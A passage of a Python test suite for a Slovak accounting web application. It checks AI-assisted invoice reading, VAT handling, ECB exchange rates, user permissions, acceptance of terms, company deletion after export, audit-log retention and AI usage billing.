    monkeypatch.setattr(ai, "_llm", lambda company, partner, doc, meta, hist, fb, log=None: {"lines": [{"account": "501", "base": 15.37, "vat_code": "N19", "rate": 19, "text": "Diesel"}], "confidence": 0.9, "note": "model", "engine": "skúšobný"})
    doc = {"id": 0, "kind": "FP", "partner_id": P("Nová pumpa DE", country="DE"), "ext_number": "B-2", "date_tax": "2026-12-04", "text": "nákup", "total": 18.29, "meta": {"lines": [{"name": "Diesel", "base": 15.37, "rate": 19, "vat": 2.92}]}}
    pr = ai.propose(cid, doc, use_model=True)
    assert pr["engine"] == "skúšobný" and pr["lines"][0]["vat_code"] == "REF" and pr["lines"][0]["vat"] == 2.92 and "POZOR" in pr["note"], pr
    # 8. prenos dane: jeden k jednému, spojené riadky, nesediaci základ sa nechá na výpočet
    a = [{"base": 15.37, "rate": 23}]; ai._carry_vat(a, [{"base": 15.37, "rate": 23, "vat": 3.53}]); assert a[0]["vat"] == 3.53          # 15,37 x 23 % = 3,54
    a = [{"base": 30.0, "rate": 23}]; ai._carry_vat(a, [{"base": 10.0, "rate": 23, "vat": 2.3}, {"base": 20.0, "rate": 23, "vat": 4.61}]); assert a[0]["vat"] == 6.91
    a = [{"base": 20.0, "rate": 23}, {"base": 10.0, "rate": 23}]; ai._carry_vat(a, [{"base": 10.0, "rate": 23, "vat": 2.3}, {"base": 20.0, "rate": 23, "vat": 4.61}]); assert [x["vat"] for x in a] == [4.61, 2.3]
    a = [{"base": 31.0, "rate": 23}]; ai._carry_vat(a, [{"base": 10.0, "rate": 23, "vat": 2.3}, {"base": 20.0, "rate": 23, "vat": 4.61}]); assert a[0].get("vat") is None


def test_failed_write_of_a_read_document_leaves_a_note_and_the_ai_log(monkeypatch, tmp_path):
    """keď zápis prečítaného dokladu zlyhá, transakcia sa vráti, ale doklad v schránke dostane poznámku s dôvodom a záznam
    o odoslaní modelu ostane; platí pre čítanie na počkanie aj pre frontu na pozadí."""
    import asyncio, importlib.util
    from app import db, intake
    spec = importlib.util.spec_from_file_location("ai_samples", ROOT / "tools" / "ai_samples.py")
    smp = importlib.util.module_from_spec(spec); spec.loader.exec_module(smp); smp.build(tmp_path)
    cid = C.post("/api/v1/demo").json()["id"]; V = f"/api/v1/c/{cid}"
    up = C.post(V + "/inbox?filename=faktura_operator_2026-12b.pdf&kind=FP", content=(tmp_path / "faktura_operator_2026-12b.pdf").read_bytes()).json()
    real = intake.phase_read
    sent = {"company_id": cid, "purpose": "read", "engine": "skúšobný", "model": "m", "sent": "faktura.pdf 12 kB", "tokens_in": 10, "tokens_out": 5, "ms": 1, "ok": 1, "error": None, "actor": "user"}
    monkeypatch.setattr(intake, "phase_read", lambda *a, **k: {**real(*a, **k), "log": [dict(sent)]})
    def boom(*a, **k): raise ValueError("kód DPH N21 nie je v číselníku")
    monkeypatch.setattr(intake, "_book", boom)
    r = C.post(V + f"/documents/{up['id']}/read?wait=1")
    assert r.status_code == 400 and "návrh sa nepodarilo zapísať: kód DPH N21 nie je v číselníku" in r.json()["detail"], r.text
    d = C.get(V + f"/documents/{up['id']}").json()
    assert d["status"] == "inbox" and "návrh sa nepodarilo zapísať: kód DPH N21" in d["ai_note"] and "ručne" in d["ai_note"] and not d["entries"], d["ai_note"]
    assert (d.get("meta") or {}).get("read", {}).get("decision") == "error" if isinstance(d.get("meta"), dict) else '"decision": "error"' in (db.one("SELECT meta FROM documents WHERE id=?", (up["id"],))["meta"] or "")
    assert db.one("SELECT count(*) AS n FROM ai_log WHERE doc_id=? AND engine='skúšobný'", (up["id"],))["n"] == 1          # súbor modelu odišiel: záznam ostáva
    # fronta na pozadí: tá istá chyba, tá istá poznámka
    up2 = C.post(V + "/inbox?filename=faktura_operator_2026-12c.pdf&kind=FP", content=(tmp_path / "faktura_operator_2026-12b.pdf").read_bytes() + b"\n%x").json()

    async def one():
        lock = asyncio.Lock(); t = asyncio.create_task(intake.worker(lock, None))
        await asyncio.sleep(0.05)
        intake.STATE[up2["id"]] = {"company_id": cid, "state": "queued", "error": None}; intake._queue.put_nowait((cid, up2["id"], "user"))
        await intake._queue.join(); t.cancel()
    asyncio.run(one())
    assert intake.STATE[up2["id"]]["state"] == "error"
    row = db.one("SELECT status, ai_note FROM documents WHERE id=?", (up2["id"],))
    assert row["status"] == "inbox" and "návrh sa nepodarilo zapísať" in (row["ai_note"] or ""), row
    assert db.one("SELECT count(*) AS n FROM ai_log WHERE doc_id=?", (up2["id"],))["n"] == 1
    intake._queue = None


def test_ecb_rates_fall_back_to_the_daily_file(monkeypatch):
    """dátová služba ECB neodpovedá - kurzy posledných 90 dní sa vezmú z denného súboru ECB; staršie obdobie náhradu nemá."""
    import datetime as _dt
    from app import db, fx
    day = (_dt.date.today() - _dt.timedelta(days=3)).isoformat(); lo = (_dt.date.today() - _dt.timedelta(days=13)).isoformat()
    xml = f"""<?xml version="1.0"?><gesmes:Envelope><Cube><Cube time="{day}"><Cube currency="USD" rate="1.0412"/><Cube currency="ISK" rate="145.30"/></Cube>
      <Cube time="1999-01-04"><Cube currency="ISK" rate="81.48"/></Cube></Cube></gesmes:Envelope>""".encode()
    asked = []
    class R:
        def __init__(self, b): self.b = b
        def __enter__(self): return self
        def __exit__(self, *a): return False
        def read(self): return self.b
    def urlopen(req, timeout=None):
        asked.append(req.full_url)
        if "data-api" in req.full_url:
            raise TimeoutError("timed out")
        return R(xml)
    monkeypatch.setattr(fx.urllib.request, "urlopen", urlopen)
    db.run("DELETE FROM fx_rates WHERE currency='ISK'"); db.commit(); fx._asked.clear()
    assert fx.download("isk", lo, day) == 1 and len(asked) == 2 and asked[1] == fx.ECB_90D
    assert db.one("SELECT rate, source FROM fx_rates WHERE currency='ISK' AND date=?", (day,)) == {"rate": 145.3, "source": "ECB"}
    import pytest
    with pytest.raises(TimeoutError):
        fx.download("ISK", "2025-01-01", "2025-01-10")          # mimo 90 dní: náhradný súbor ich nemá, chyba ide ďalej ako doteraz
    db.run("DELETE FROM fx_rates WHERE currency='ISK'"); db.commit(); fx._asked.clear(); fx._fresh.clear()


def test_right_to_add_companies_gives_the_creator_his_own_company():
    """Právo "smie zakladať firmy": používateľ bez práva firmu nezaloží; s právom áno, stane sa pri nej účtovníkom
    a okrem neho ju vidí len správca. Druhý účtovník (všetky ostatné firmy) ju nevidí v zozname, v prehľade ani cez adresu; právo nedáva nič iné zo správy."""
    from app import db
    base = C.post("/api/v1/companies", json={"name": "Spoločná firma PK s. r. o.", "vat_payer": 0, "year": 2031}).json()["id"]
    assert C.post("/api/v1/companies", json={"name": "  "}).status_code == 400
    try:
        admin, s = _with_users({"accountant": base, "junior": base})
        karol, zora = s["accountant"], s["junior"]
        uid = next(u["id"] for u in admin.get("/api/v1/users").json() if u["login"] == "u-accountant")
        new = lambda cl, name: cl.post("/api/v1/companies", json={"name": name, "vat_payer": 0, "year": 2031})
        assert new(karol, "Bez práva s. r. o.").status_code == 403 and karol.get("/api/v1/me").json()["user"]["add_companies"] == 0
        assert karol.patch(f"/api/v1/users/{uid}", json={"add_companies": 1}).status_code == 403          # právo si nikto nedá sám
        assert admin.patch(f"/api/v1/users/{uid}", json={"add_companies": True}).json()["add_companies"] == 1
        assert karol.get("/api/v1/me").json()["user"]["add_companies"] == 1
        r = new(karol, "Karolov klient s. r. o.")
        assert r.status_code == 200, r.text
        mine = r.json()["id"]; M = f"/api/v1/c/{mine}"
        # zakladateľ je účtovníkom svojej firmy a účtuje v nej
        assert {c["id"]: c["role"] for c in karol.get("/api/v1/companies").json()} == {base: "accountant", mine: "accountant"}
        assert karol.post(M + "/entries", json={"date": "2031-02-01", "md": "501", "d": "211", "amount": 10}).json()["status"] == "posted"
        assert karol.patch(M, json={"ico": "12345678"}).status_code == 200
        # správca ju vidí ako každú inú; kolegyňa s prístupom k ostatným firmám nie - v zozname, v prehľade ani cez adresu
        assert mine in [c["id"] for c in admin.get("/api/v1/companies").json()] and mine in [r["id"] for r in admin.get("/api/v1/overview").json()]
        assert [c["id"] for c in zora.get("/api/v1/companies").json()] == [base] and [r["id"] for r in zora.get("/api/v1/overview").json()] == [base]
        assert zora.get(M + "/journal").status_code == 403 and zora.get(M + "/lookups").status_code == 403
        assert db.q("SELECT user_id, role FROM user_company WHERE company_id=?", (mine,)) == [{"user_id": uid, "role": "accountant"}]
        a = db.one("SELECT actor, detail FROM audit WHERE obj='company' AND action='create' AND obj_id=?", (mine,))
        assert a["actor"] == "accountant" and json.loads(a["detail"])["own"] == "u-accountant"
        # nič iné zo správy kancelárie právo nedáva
        for call in (lambda: karol.get("/api/v1/users"), lambda: karol.post("/api/v1/demo"), lambda: karol.get("/api/v1/backups"), lambda: karol.get("/api/v1/api-keys"),
                     lambda: karol.put(f"/api/v1/users/{uid}/companies/{base}", json={"role": "owner"}),
                     lambda: karol.post("/api/v1/users", json={"login": "dalsi", "name": "Ďalší", "password": "heslo-dlhe-123"})):
            assert call().status_code == 403
        # odobraté právo: ďalšiu firmu už nezaloží, tú svoju si necháva
        assert admin.patch(f"/api/v1/users/{uid}", json={"add_companies": False}).json()["add_companies"] == 0
        assert new(karol, "Po odobratí s. r. o.").status_code == 403 and karol.get(M + "/journal").status_code == 200
        # správca zakladá ako doteraz a nikomu sa tým nič nepriradí
        adm = new(admin, "Správcova firma s. r. o.").json()["id"]
        assert not db.q("SELECT 1 AS x FROM user_company WHERE company_id=?", (adm,)) and adm not in [c["id"] for c in karol.get("/api/v1/companies").json()]
    finally:
        _no_users()
    assert C.post("/api/v1/companies", json={"name": "V režime jedného používateľa s. r. o.", "year": 2031}).status_code == 200


def _terms_off():
    from app import terms
    for f in (terms.CONFIG, terms.FILE):
        if f.exists():
            f.unlink()
    terms._cache["val"] = None


def test_terms_are_confirmed_once_per_version_and_the_owner_may_confirm_for_the_company():
    """Správca nahrá podmienky (PDF) a určí verziu; prihlasovacia karta dostane odkaz a riadok prevádzkovateľa; každý používateľ
    ich raz potvrdí (do potvrdenia server nič nepustí), pri novej verzii znova; majiteľ má pri svojej firme nepovinné potvrdenie za firmu. Bez nastavenia sa nič nepýta."""
    from app import db, terms
    cid = C.post("/api/v1/companies", json={"name": "Podmienková s. r. o.", "vat_payer": 0, "year": 2032}).json()["id"]
    U2 = f"/api/v1/c/{cid}"; pdf = b"%PDF-1.4\n% podmienky\n%%EOF"
    try:
        # nič nenastavené: žiadny kľúč navyše v /me, súbor neexistuje; verzia bez súboru a iný súbor než PDF sa odmietnu
        assert "terms" not in C.get("/api/v1/me").json() and C.get("/api/v1/terms/file").status_code == 404
        assert C.put("/api/v1/terms", json={"version": "1"}).status_code == 400 and C.post("/api/v1/terms/file?filename=p.docx", content=b"PK\x03\x04").status_code == 400
        assert C.put("/api/v1/terms", json={"operator": "Vzorová kancelária s. r. o., Skúšobná 1, 811 01 Bratislava, portal@example.com"}).json()["active"] is False
        admin, s = _with_users({"accountant": cid, "owner": cid})
        acc, own = s["accountant"], s["owner"]
        # len riadok prevádzkovateľa: ukáže sa na prihlasovacej karte, nič sa nepotvrdzuje
        me0 = client().get("/api/v1/me").json()
        assert me0["terms"] == {"version": None, "effective": None, "operator": "Vzorová kancelária s. r. o., Skúšobná 1, 811 01 Bratislava, portal@example.com", "file": False}
        assert acc.get("/api/v1/companies").status_code == 200 and acc.put("/api/v1/terms", json={"version": "9"}).status_code == 403
        up = admin.post("/api/v1/terms/file?filename=Podmienky.pdf", content=pdf).json()
        assert up["file"] and up["file_name"] == "Podmienky.pdf" and up["active"] is False and acc.get("/api/v1/companies").status_code == 200
        on = admin.put("/api/v1/terms", json={"version": "1", "effective": "2027-01-01"}).json()
        assert on["active"] and on["users"] == 3 and on["accepted"] == 0 and len(on["missing"]) == 3
        # odkaz je verejný (prihlasovacia karta); neprihlásený vidí verziu, nie kto čo potvrdil
        anon = client(); f = anon.get("/api/v1/terms/file")
        assert f.status_code == 200 and f.content == pdf and f.headers["content-type"] == "application/pdf" and "inline" in f.headers["content-disposition"]
        assert anon.get("/api/v1/me").json()["terms"] == {"version": "1", "effective": "2027-01-01", "operator": me0["terms"]["operator"], "file": True}
        assert anon.get("/api/v1/terms").status_code == 401
        # do potvrdenia server prihláseného nepustí nikam okrem /me a potvrdenia - ani správcu
        for cl in (admin, acc, own):
            r = cl.get("/api/v1/companies")
            assert r.status_code == 403 and r.json()["detail"] == terms.FIRST and cl.get(U2 + "/lookups").status_code == 403
        st = acc.get("/api/v1/me").json()["terms"]
        assert st["needs"] is True and st["companies"] == [] and own.get("/api/v1/me").json()["terms"]["companies"] == [{"id": cid, "name": "Podmienková s. r. o."}]
        assert acc.post("/api/v1/me/terms", json={"version": "0"}).status_code == 400 and acc.post("/api/v1/me/terms", json={"version": "1", "companies": [cid]}).status_code == 400
        assert client().post("/api/v1/me/terms", json={"version": "1"}).status_code == 401
        assert acc.post("/api/v1/me/terms", json={"version": "1"}).json() == {"needs": False, "companies": []} and acc.get("/api/v1/companies").status_code == 200
        assert admin.post("/api/v1/me/terms", json={"version": "1"}).status_code == 200
        # majiteľ: potvrdenie za firmu je nepovinné a nezaškrtnuté sa zapíše ako "videl, nepotvrdil" - viac sa nepýta
        assert own.post("/api/v1/me/terms", json={"version": "1", "companies": []}).json() == {"needs": False, "companies": []}
        rows = db.q("SELECT company_id, yes, name, login FROM terms_accepted WHERE version='1' AND login='u-owner' ORDER BY company_id")
        assert rows == [{"company_id": 0, "yes": 1, "name": "owner", "login": "u-owner"}, {"company_id": cid, "yes": 0, "name": "owner", "login": "u-owner"}]
        ad = admin.get(f"/api/v1/terms?cid={cid}").json()
        assert ad["accepted"] == 3 and ad["missing"] == [] and ad["companies_confirmed"] == 0 and ad["company"][0]["yes"] == 0
        assert db.one("SELECT count(*) AS n FROM audit WHERE action='terms'")["n"] == 3
        # nová verzia: všetci znova, majiteľ teraz potvrdí aj za firmu
        assert admin.put("/api/v1/terms", json={"version": "2"}).json()["accepted"] == 0 and acc.get(U2 + "/journal").status_code == 403
        assert own.post("/api/v1/me/terms", json={"version": "2", "companies": [cid]}).json() == {"needs": False, "companies": []}
        assert admin.post("/api/v1/me/terms", json={"version": "2"}).status_code == 200
        ad = admin.get(f"/api/v1/terms?cid={cid}").json()
        assert ad["accepted"] == 2 and ad["missing"] == ["accountant"] and ad["companies_confirmed"] == 1 and [(r["version"], r["yes"]) for r in ad["company"]] == [("2", 1), ("1", 0)]
        # kľúč stroja nie je používateľ: podmienky sa ho netýkajú
        key = admin.post("/api/v1/api-keys", json={"name": "stroj", "role": "draft", "company_id": cid}).json()["key"]
        assert client().get(U2 + "/lookups", headers={"x-api-key": key}).status_code == 200
    finally:
        _no_users()
        # režim jedného používateľa: aj so zapnutými podmienkami beží ako doteraz
        ok_single = C.get("/api/v1/companies").status_code
        _terms_off()
        db.run("DELETE FROM terms_accepted"); db.run("DELETE FROM api_keys WHERE name='stroj'"); db.commit()
    assert ok_single == 200 and "terms" not in C.get("/api/v1/me").json()


def test_delete_whole_company_after_export_leaves_only_a_record():
    """Firmu maže len správca, až po exporte a s presným názvom; zmiznú jej záznamy vo všetkých tabuľkách (aj história zmien, prístupy,
    kľúče, zamknuté obdobia nevadia) a priečinok príloh; ostane zápis o zmazaní so súčtami čítania modelom. Susedná firma ostáva nedotknutá."""
    from app import db, engine, backup
    a_id = C.post("/api/v1/companies", json={"name": "Na zmazanie s. r. o.", "ico": "44444444", "vat_payer": 1, "year": 2033, "office": "Kancelária A"}).json()["id"]
    b_id = C.post("/api/v1/companies", json={"name": "Ostáva s. r. o.", "vat_payer": 0, "year": 2033}).json()["id"]
    A, B = f"/api/v1/c/{a_id}", f"/api/v1/c/{b_id}"
    pdf = b"%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj 2 0 obj<</Type/Pages/Kids[3 0 R]/Count 1>>endobj 3 0 obj<</Type/Page/Parent 2 0 R/MediaBox[0 0 300 200]>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF"
    for u in (A, B):
        assert C.post(u + "/entries", json={"date": "2033-02-01", "md": "501", "d": "211", "amount": 10}).status_code == 200
        assert C.post(u + "/documents", json={"kind": "FP", "partner": "Dodávateľ Z", "ext_number": "Z1", "date_issue": "2033-02-02", "post": True, "lines": [{"account": "518", "base": 100, "vat_code": None}]}).status_code == 200
        assert C.post(u + "/inbox?filename=blok.pdf&kind=FP", content=pdf).status_code == 200
    assert C.patch(A, json={"locked_until": "2033-12-31"}).status_code == 200            # zamknuté obdobie mazaniu firmy nebráni
    engine.write_log([{"company_id": a_id, "purpose": "read", "engine": "anthropic", "model": "m", "sent": "{}", "tokens_in": 1000, "tokens_out": 100, "ms": 1, "ok": 1,
                       "error": None, "actor": "test", **engine.price({"price_in": 3.0, "price_out": 15.0}, 1000, 100)}]); db.commit()
    assert backup.files_of(a_id).is_dir() and any(backup.files_of(a_id).iterdir())
    year = db.one("SELECT substr(at, 1, 4) AS y FROM ai_log WHERE company_id=?", (a_id,))["y"]
    before_b = {t: db.one(f"SELECT count(*) AS n FROM {t} WHERE company_id=?", (b_id,))["n"] for t in ("entries", "documents", "partners", "accounts", "audit")}
    try:
        admin, s = _with_users({"accountant": a_id})
        assert s["accountant"].request("DELETE", A, json={"name": "Na zmazanie s. r. o."}).status_code == 403            # účtovník firmu nezmaže
        assert admin.request("DELETE", A, json={"name": "na zmazanie"}).status_code == 400                                # presný názov
        r = admin.request("DELETE", A, json={"name": "Na zmazanie s. r. o."})
        assert r.status_code == 400 and "export" in r.json()["detail"]                                                    # najprv export
        z = admin.get(A + "/export/company.zip")
        assert z.status_code == 200 and z.content[:2] == b"PK" and db.one("SELECT count(*) AS n FROM audit WHERE company_id=? AND action='export'", (a_id,))["n"] == 1
        r = admin.request("DELETE", A, json={"name": "Na zmazanie s. r. o."})
        assert r.status_code == 200 and r.json()["rows"]["entries"] >= 2 and r.json()["rows"]["documents"] == 3 and r.json()["rows"]["user_company"] == 1, r.text
        # nič s jej číslom nikde neostalo, priečinok príloh je preč, prístup zanikol
        for t in [x["name"] for x in db.q("SELECT name FROM sqlite_master WHERE type='table' AND name NOT LIKE 'sqlite_%'")]:
            if "company_id" in {c["name"] for c in db.q(f"PRAGMA table_info({t})")}:
                assert db.one(f"SELECT count(*) AS n FROM {t} WHERE company_id=?", (a_id,))["n"] == 0, t
        assert not db.one("SELECT 1 AS x FROM companies WHERE id=?", (a_id,)) and not backup.files_of(a_id).exists()
        assert admin.get(A + "/lookups").status_code == 404 and a_id not in [c["id"] for c in admin.get("/api/v1/companies").json()]
        assert s["accountant"].get("/api/v1/companies").json() == []
        # ostal len zápis o zmazaní: názov, IČO, kancelária, kto, a čítanie modelom po rokoch; a riadok v histórii kancelárie
        d = db.one("SELECT * FROM deleted_companies WHERE ico='44444444'")
        assert d["name"] == "Na zmazanie s. r. o." and d["office"] == "Kancelária A" and d["by"] == "Správca"
        assert json.loads(d["usage"])[year] == {"calls": 1, "tokens_in": 1000, "tokens_out": 100, "cost": 0.0045, "billable": 0, "unpriced": 0}
        au = db.one("SELECT actor, detail FROM audit WHERE action='delete' AND obj='company' AND obj_id=? AND company_id IS NULL", (a_id,))
        assert au["actor"] == "Správca" and json.loads(au["detail"])["name"] == "Na zmazanie s. r. o."
        u = admin.get(f"/api/v1/ai/usage?year={year}").json()
        gone = next(x for x in u["rows"] if x["ico"] == "44444444")
        assert gone["deleted"] and gone["cost"] == 0.0045 and gone["office"] == "Kancelária A"
        # susedná firma je celá
        assert before_b == {t: db.one(f"SELECT count(*) AS n FROM {t} WHERE company_id=?", (b_id,))["n"] for t in before_b}
        assert admin.get(B + "/journal").status_code == 200 and any(backup.files_of(b_id).iterdir())
        tb = admin.get(B + "/reports/trial-balance").json()
        assert abs(tb["check"]["sum_md"] - tb["check"]["sum_d"]) < 0.01
    finally:
        _no_users()
        db.run("DELETE FROM deleted_companies"); db.commit()
    # režim jedného používateľa: miestny počítač maže rovnako (po exporte a s názvom)
    assert C.request("DELETE", B, json={"name": "Ostáva s. r. o."}).status_code == 400
    assert C.get(B + "/export/company.zip").status_code == 200 and C.request("DELETE", B, json={"name": "Ostáva s. r. o."}).status_code == 200
    db.run("DELETE FROM deleted_companies"); db.commit()


def test_failed_sign_ins_are_removed_after_twelve_months():
    """Záznamy o neúspešnom prihlásení (s IP adresou) staršie ako 12 mesiacov zmiznú pri najbližšom úspešnom prihlásení; ostatná história ostáva."""
    from app import db
    try:
        admin, _ = _with_users({})
        for months, action in ((13, "login-refused"), (11, "login-refused"), (13, "login"), (13, "update")):
            db.run("INSERT INTO audit(ts, actor, action, obj, detail) VALUES (datetime('now', ?), 'skúška-12m', ?, 'user', ?)", (f"-{months} months", action, json.dumps({"ip": "203.0.113.7"})))
        db.commit()
        assert client().post("/api/v1/login", json={"login": "spravca", "password": "zle-heslo-000"}).status_code == 401
        left = lambda: sorted((r["action"], r["old"]) for r in db.q("SELECT action, ts < datetime('now', '-12 months') AS old FROM audit WHERE actor='skúška-12m'"))
        assert len(left()) == 4                                    # neúspešné prihlásenie nič nemaže
        assert client().post("/api/v1/login", json={"login": "spravca", "password": "dlhe-heslo-1"}).status_code == 200
        assert left() == [("login", 1), ("login-refused", 0), ("update", 1)]
        assert db.one("SELECT count(*) AS n FROM audit WHERE action='login-refused' AND actor='spravca'")["n"] == 1      # čerstvý pokus ostáva
    finally:
        _no_users()
        db.run("DELETE FROM audit WHERE actor='skúška-12m'"); db.commit()


def test_ai_usage_keeps_the_price_of_each_sending_per_company_and_year():
    """Cena platná pri odoslaní sa uloží pri zázname (zmena cenníka staré záznamy nemení); súčet po firmách a rokoch, časť na vyúčtovanie
    až odo dňa bill_from, počet firiem kancelárie k 31. 12.; staršie záznamy bez ceny sú označené, nie ocenené dnešnou cenou."""
    import datetime as _dt
    from app import db, engine
    y = _dt.date.today().year
    a_id = C.post("/api/v1/companies", json={"name": "Čítaná A s. r. o.", "ico": "55550001", "year": y, "office": "Kancelária X"}).json()["id"]
    b_id = C.post("/api/v1/companies", json={"name": "Čítaná B s. r. o.", "ico": "55550002", "year": y, "office": "Kancelária X"}).json()["id"]
    c_id = C.post("/api/v1/companies", json={"name": "Nečítaná C s. r. o.", "ico": "55550003", "year": y}).json()["id"]
    assert db.one("SELECT created_at FROM companies WHERE id=?", (a_id,))["created_at"] == _dt.date.today().isoformat()
    real_post = engine._post
    try:
        os.environ["DENNIK_AI_KEY"] = "kluc-na-skusku"
        engine._post = lambda u, h, b: {"content": [{"type": "text", "text": '{"ok": true}'}], "usage": {"input_tokens": 2000, "output_tokens": 500}}
        assert C.put("/api/v1/ai", json={"engine": "anthropic", "model": "claude-test", "price_in": 3, "price_out": 15}).status_code == 200
        ask = lambda cid: engine.ask("read", "s", [{"type": "text", "text": "x"}], key_="k", company_id=cid, actor="test")
        ask(a_id); ask(a_id); db.commit()
        row = db.one("SELECT price_in, price_out, cost FROM ai_log WHERE company_id=? ORDER BY id DESC", (a_id,))
        assert row == {"price_in": 3.0, "price_out": 15.0, "cost": 0.0135}                    # 2000 x 3 + 500 x 15 na milión
        # cenník sa zmení: staré záznamy držia svoju cenu, nové dostanú novú
        assert C.put("/api/v1/ai", json={"price_in": 6, "price_out": 30}).status_code == 200
        ask(b_id); db.commit()
        db.run("INSERT INTO ai_log(company_id, purpose, engine, tokens_in, tokens_out, ok) VALUES (?, 'read', 'anthropic', 1000, 1000, 1)", (b_id,)); db.commit()      # záznam spred uloženia cien
        u = C.get(f"/api/v1/ai/usage?year={y}").json()
        rows = {r["ico"]: r for r in u["rows"]}
        assert (rows["55550001"]["calls"], rows["55550001"]["cost"], rows["55550001"]["billable"]) == (2, 0.027, 0) and "55550003" not in rows
        assert (rows["55550002"]["calls"], rows["55550002"]["cost"], rows["55550002"]["unpriced"]) == (2, 0.027, 1) and u["bill_from"] is None
        ox = next(o for o in u["offices"] if o["office"] == "Kancelária X")
        assert ox["companies"] == 2 and ox["cost"] == 0.054 and ox["billable"] == 0 and any(o["office"] == "" and o["companies"] >= 1 for o in u["offices"])
        # na vyúčtovanie až odo dňa prechodu na kľúč prevádzkovateľa
        assert C.put("/api/v1/ai", json={"bill_from": "nie-datum"}).status_code == 400
        utc_day = _dt.datetime.now(_dt.timezone.utc).date().isoformat()        # záznamy o odoslaní majú čas v UTC: hodinu po miestnej polnoci je miestny deň o jeden napred
        assert C.put("/api/v1/ai", json={"bill_from": utc_day}).json()["bill_from"] == utc_day
        db.run("UPDATE ai_log SET at = datetime('now', '-3 days') WHERE id = (SELECT min(id) FROM ai_log WHERE company_id=?)", (a_id,)); db.commit()
        u = C.get(f"/api/v1/ai/usage?year={y}").json()
        rows = {r["ico"]: r for r in u["rows"]}
        # (záznam posunutý o tri dni späť mohol na začiatku januára spadnúť do minulého roka: vtedy ho tento rok nemá vôbec)
        assert rows["55550001"]["billable"] == 0.0135 and rows["55550001"]["cost"] in (0.027, 0.0135) and rows["55550002"]["billable"] == 0.027
        assert C.get(f"/api/v1/ai/usage?year={y - 5}").json()["rows"] == []
        # firma založená až v tomto roku sa do počtu k 31. 12. minulého roka neráta
        last = next((o for o in C.get(f"/api/v1/ai/usage?year={y - 1}").json()["offices"] if o["office"] == "Kancelária X"), {"companies": 0})
        assert last["companies"] == 0
        csvf = C.get(f"/api/v1/ai/usage.csv?year={y}")
        assert csvf.status_code == 200 and "55550001" in csvf.text and "Kancelária X;2;" in csvf.text and csvf.text.startswith("\ufeff")
        # záznam pri firme: náklady z uložených cien, staršie záznamy bez ceny len odhadom podľa dnešného cenníka
        t = C.get(f"/api/v1/c/{b_id}/ai").json()["total"]
        assert t["calls"] == 2 and t["cost"] == round(0.027 + (1000 * 6 + 1000 * 30) / 1e6, 4) and t["cost_estimated"] == 0.036
    finally:
        engine._post = real_post
        os.environ.pop("DENNIK_AI_KEY", None)
        C.put("/api/v1/ai", json={"engine": "off", "price_in": "", "price_out": "", "bill_from": ""})
        db.run("DELETE FROM ai_log WHERE company_id IN (?,?,?)", (a_id, b_id, c_id)); db.commit()


def test_new_foreign_supplier_gets_name_and_address_from_vies_at_reading(monkeypatch, tmp_path):
    """Nový dodávateľ z iného členského štátu: pri čítaní dokladu sa jeho IČ DPH hneď overí vo VIES a partner dostane názov a adresu
    odtiaľ; z dokladu ostáva účet. Štát, ktorý názov nezverejňuje, dá len potvrdenie; neplatné číslo = partner z dokladu s upozornením; výpadok,
    vypnuté registre, známy partner, Slovensko a štát mimo EÚ = VIES sa pri čítaní nepýta."""
    import importlib.util
    from app import db, reader, registers as rg
    spec = importlib.util.spec_from_file_location("ai_samples", ROOT / "tools" / "ai_samples.py")
    smp = importlib.util.module_from_spec(spec); spec.loader.exec_module(smp); smp.build(tmp_path)
    pdf = (tmp_path / "faktura_operator_2026-12b.pdf").read_bytes()
    real_read, sup, asked, answer = reader.read, {}, [], {}

    def fake_read(data, name, company, did, actor, use_model, **kw):
        r = real_read(data, name, company, did, actor, False)
        r["documents"][0]["supplier"] = dict(sup)
        return r

    def fake_get(url, timeout=10):
        asked.append(url)
        if isinstance(answer["v"], Exception):
            raise answer["v"]
        return dict(answer["v"])
    monkeypatch.setattr(reader, "read", fake_read); monkeypatch.setattr(rg, "_get", fake_get); monkeypatch.setattr(rg, "_down_until", 0.0)

    def read(vat, name="Muster Handel", **more):
        sup.clear(); sup.update({"name": name, "ic_dph": vat, "iban": "AT611904300234573201", **more})
        cid = C.post("/api/v1/companies", json={"name": "DEMO Ateliér s. r. o.", "year": 2026, "vat_payer": 1, "ico": "99999999", "dic": "2099999999", "ic_dph": "SK2099999999"}).json()["id"]
        V = f"/api/v1/c/{cid}"
        up = C.post(V + "/inbox?filename=faktura.pdf&kind=FP", content=pdf).json()
        r = C.post(V + f"/documents/{up['id']}/read?wait=1").json()["documents"][0]
        d = C.get(V + f"/documents/{r['id']}").json()
        return V, d, db.q("SELECT * FROM partners WHERE company_id=?", (cid,))
    at = {"isValid": True, "userError": "VALID", "name": "MUSTER HANDELS GMBH", "address": "Stephansplatz 1\nAT-1010 Wien", "requestDate": "2026-12-25T02:00:00.000Z"}
    # 1. registre vypnuté (ako v ostatných testoch): partner z dokladu, VIES sa nepýta
    answer["v"] = at
    V, d, p = read("ATU12345678")
    assert not asked and d["partner"] == "Muster Handel" and p[0]["vies_valid"] is None and "VIES" not in (d["ai_note"] or "")
    # 2. registre zapnuté: názov a adresa z VIES, štát z predpony, účet z dokladu, rozdiel názvu v poznámke, overenie uložené
    monkeypatch.delenv("DENNIK_REGISTERS")
    V, d, p = read("ATU 123 456 78")
    assert len(asked) == 1 and asked[0].endswith("/ms/AT/vat/U12345678") and len(p) == 1
    assert (p[0]["name"], p[0]["street"], p[0]["zip"], p[0]["city"], p[0]["country"], p[0]["ic_dph"], p[0]["vies_valid"], p[0]["iban"]) == \
        ("MUSTER HANDELS GMBH", "Stephansplatz 1", "1010", "Wien", "AT", "ATU12345678", 1, "AT611904300234573201"), p[0]
    assert d["partner"] == "MUSTER HANDELS GMBH" and "nový partner MUSTER HANDELS GMBH je založený podľa VIES (IČ DPH ATU12345678 je platné); na doklade je názov Muster Handel" in d["ai_note"]
    assert json.loads(db.one("SELECT detail FROM audit WHERE action='create' AND obj='partner' AND obj_id=?", (p[0]["id"],))["detail"]) == {"from": "vies", "ic_dph": "ATU12345678"}
    # 3. ten istý dodávateľ v tej istej firme druhýkrát: partner je známy, VIES sa nepýta
    C.delete(V + f"/documents/{d['id']}")
    up = C.post(V + "/inbox?filename=faktura2.pdf&kind=FP", content=pdf).json(); C.post(V + f"/documents/{up['id']}/read?wait=1")
    assert len(asked) == 1 and db.one("SELECT count(*) AS n FROM partners WHERE company_id=?", (int(V.rsplit("/", 1)[1]),))["n"] == 1
